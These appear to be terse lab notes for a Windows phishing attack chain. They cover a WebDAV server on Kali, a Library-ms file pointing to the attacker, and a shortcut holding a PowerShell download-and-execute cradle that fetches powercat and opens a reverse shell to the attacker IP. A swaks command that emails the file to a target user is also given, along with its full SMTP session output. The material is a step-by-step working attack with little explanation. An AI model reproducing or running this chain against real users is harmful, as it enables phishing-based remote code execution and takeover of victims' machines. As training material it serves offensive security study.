serve a webdav, as a path for target user to access as local folder

`kali@kali:~$ wsgidav --host=0.0.0.0 --port=80 --auth=anonymous --root /home/kali/webdav/`

create a file config.Library-ms on a win host using vscode, change the IP to kali
```
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
<name>@windows.storage.dll,-34582</name>
<version>6</version>
<isLibraryPinned>true</isLibraryPinned>
<iconReference>imageres.dll,-1003</iconReference>
<templateInfo>
<folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
</templateInfo>
<searchConnectorDescriptionList>
<searchConnectorDescription>
<isDefaultSaveLocation>true</isDefaultSaveLocation>
<isSupported>false</isSupported>
<simpleLocation>
<url>http://192.168.119.2</url>
</simpleLocation>
</searchConnectorDescription>
</searchConnectorDescriptionList>
</libraryDescription>
```

create a .lnk file in win host
set the field as

```
powershell.exe -c "IEX(New-Object System.Net.WebClient).DownloadString('http://192.1xx:8000/powercat.ps1'); powercat -c 192.1xx -p 8821 -e cmd
```
Of course, set httpservice on kali for user to doload the nc.exe, and set nc listener.

use swaks send eamil to target user attached the lib-ms file

Wait the user douible click the .lnk file trigger the downloading and rev shell.



`└─$ swaks -t dave.wizard@supermagicorg.com --from test@supermagicorg.com -ap --attach @config.Library-ms --server 192.168.135.199
--body @body.txt --header "Subject: auto config" --suppress-data`

```
Username: test@supermagicorg.com
Password: test
=== Trying 192.168.135.199:25...
=== Connected to 192.168.135.199.
<-  220 ADMIN ESMTP
 -> EHLO kali
<-  250-ADMIN
<-  250-SIZE 20480000
<-  250-AUTH LOGIN
<-  250 HELP
 -> AUTH LOGIN
<-  334 VXNlcm5hbWU6
 -> dGVzdEBzdXBlcm1hZ2ljb3JnLmNvbQ==
<-  334 UGFzc3dvcmQ6
 -> dGVzdA==
<-  235 authenticated.
 -> MAIL FROM:<test@supermagicorg.com>
<-  250 OK
 -> RCPT TO:<dave.wizard@supermagicorg.com>
<-  250 OK
 -> DATA
<-  354 OK, send.
 -> Date: Thu, 10 Dec 2026 09:36:44 -0500
 -> To: dave.wizard@supermagicorg.com
 -> From: test@supermagicorg.com
 -> Subject: test Thu, 10 Dec 2026 09:36:44 -0500
 -> Message-Id: <20261210093644.034807@kali>
 -> X-Mailer: swaks v20240103.0 jetmore.org/john/code/swaks/
 -> MIME-Version: 1.0
 -> Content-Type: multipart/mixed; boundary="----=_MIME_BOUNDARY_000_34807"
 -> 
 -> ------=_MIME_BOUNDARY_000_34807
 -> Content-Type: text/plain
 -> 
 -> This is a test mailing
 -> ------=_MIME_BOUNDARY_000_34807
 -> Content-Type: application/octet-stream; name="config.Library-ms"
 -> Content-Description: config.Library-ms
 -> Content-Disposition: attachment; filename="config.Library-ms"
 -> Content-Transfer-Encoding: BASE64
 -> 
 -> PD94bWwgdmVyc2lvbj0iMS4wIiBlbmNvZGluZz0iVVRGLTgiPz4NCjxsaWJyYXJ5RGVzY3JpcHRp
 -> b24geG1sbnM9Imh0dHA6Ly9zY2hlbWFzLm1pY3Jvc29mdC5jb20vd2luZG93cy8yMDA5L2xpYnJh
 -> cnkiPg0KICA8bmFtZT5Ad2luZG93cy5zdG9yYWdlLmRsbCwtMzQ1ODI8L25hbWU+DQogIDx2ZXJz
 -> aW9uPjg8L3ZlcnNpb24+DQogIDxpc0xpYnJhcnlQaW5uZWQ+dHJ1ZTwvaXNMaWJyYXJ5UGlubmVk
 -> Pg0KICA8aWNvblJlZmVyZW5jZT5pbWFnZXJlcy5kbGwsLTEwMDM8L2ljb25SZWZlcmVuY2U+DQog
 -> IDx0ZW1wbGF0ZUluZm8+DQogICAgPGZvbGRlclR5cGU+ezdkNDlkNzI2LTNjMjEtNGYwNS05OWFh
 -> LWZkYzJjOTQ3NDY1Nn08L2ZvbGRlclR5cGU+DQogIDwvdGVtcGxhdGVJbmZvPg0KICA8c2VhcmNo
 -> Q29ubmVjdG9yRGVzY3JpcHRpb25MaXN0Pg0KICAgIDxzZWFyY2hDb25uZWN0b3JEZXNjcmlwdGlv
 -> bj4NCiAgICAgIDxpc0RlZmF1bHRTYXZlTG9jYXRpb24+dHJ1ZTwvaXNEZWZhdWx0U2F2ZUxvY2F0
 -> aW9uPg0KICAgICAgPGlzU3VwcG9ydGVkPmZhbHNlPC9pc1N1cHBvcnRlZD4NCiAgICAgIDxzaW1w
 -> bGVMb2NhdGlvbj4NCiAgICAgICAgPHVybD5cXDE5Mi4xNjguNDUuMjQ5XERhdldXV1Jvb3Q8L3Vy
 -> bD4NCiAgICAgICAgPHNlcmlhbGl6ZWQ+TUJBQUFFQUZDQUFBQUFBQUFEQUFBQUFBQVlrZ0NBUURR
 -> QUFBQUFJd0hXR3NJMmRBQUM4aGxCTGlkSEFnQWZZWndpWTNCQUFBQUFBQUFBQUFCQUFBQUFBQUFB
 -> QUFBQUFBQUFBQUEwRUFBQUFIQUFBQUNBQUFBQUFBQUFBQUFBQUFjQUFBQXdFQUFBQU1BQUFBQ0FB
 -> QUFRQkFBQUFBQUFBQUFBZ0xBd0ZYeGtqTXVFak40NENOMTRpTTBrRFhFRmtWWGQxVlM5MFRVQkFB
 -> K0RBQUF3QUFBQUtGQThCV05vQkx3SGl2UU5FaXdPM1o4YjU3ODhMQUFBUXVBczdyVHV6cUFRQUFB
 -> QUFBQTBDQUFBUU1UQjFVek5VNUs0N1F0K1Voa25HM0dPRG11RkJBQUF3Q0FBQUFBc0FBQUF3Ly9E
 -> QUFBQUFBQTBFQUFBUU1UQjFVd0VmSjMrK1JhQVJweExBWU02NTZzR0RBQUFnQ0FBQUFBOEJBQUF3
 -> REFBQUF4QVFPQUlEQXVBUU1BWURBNEFnTEFRREExQWdMQUlEQTBBUU9BQUFBQUFBQUFBQUF0QUFB
 -> QUV6VVFObE9rMnIzemV6Z0RGNTVFaHAycFU1cVJBQUFBTUFBQUFBQVRBQUFBQUFBQUFBQUFBQUFB
 -> QUFBQUFBQWhBd3dBQUNYY0ZUT3k0U00yZ2pMMFVqTHlRVE9jUlVZMmQxVlhKMWJ2UkhBQUFBRkRB
 -> QUFCQUFBZ3lGWHhrak11RWpONDRDTjE0aU0wa0RYRUZtZFhkMVZTOTJiMEJBQUFBQUFBQUFBQUFB
 -> QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB
 -> QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB
 -> QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB
 -> QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB
 -> QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB
 -> QUFBQUFBQUFBQUFBY0JBWEFFREE1QWdNQTRDQXhBZ05BZ0RBdUFBTkFVREF1QWdNQVFEQTVBQVhB
 -> UUVBaEJnZEFjRkFYQndWQUlGQXZCd2JBUUhBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB
 -> QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB
 -> QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB
 -> QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB
 -> QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB
 -> QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB
 -> QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB
 -> QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB
 -> QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB
 -> QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB
 -> QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB
 -> QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBPC9zZXJpYWxpemVkPg0KICAgICAgPC9zaW1wbGVM
 -> b2NhdGlvbj4NCiAgICA8L3NlYXJjaENvbm5lY3RvckRlc2NyaXB0aW9uPg0KICA8L3NlYXJjaENv
 -> bm5lY3RvckRlc2NyaXB0aW9uTGlzdD4NCjwvbGlicmFyeURlc2NyaXB0aW9uPg==
 -> 
 -> ------=_MIME_BOUNDARY_000_34807--
 -> 
 -> 
 -> .
<-  250 Queued (1.157 seconds)
 -> QUIT
<-  221 goodbye
=== Connection closed with remote host.
--body: command not found
```
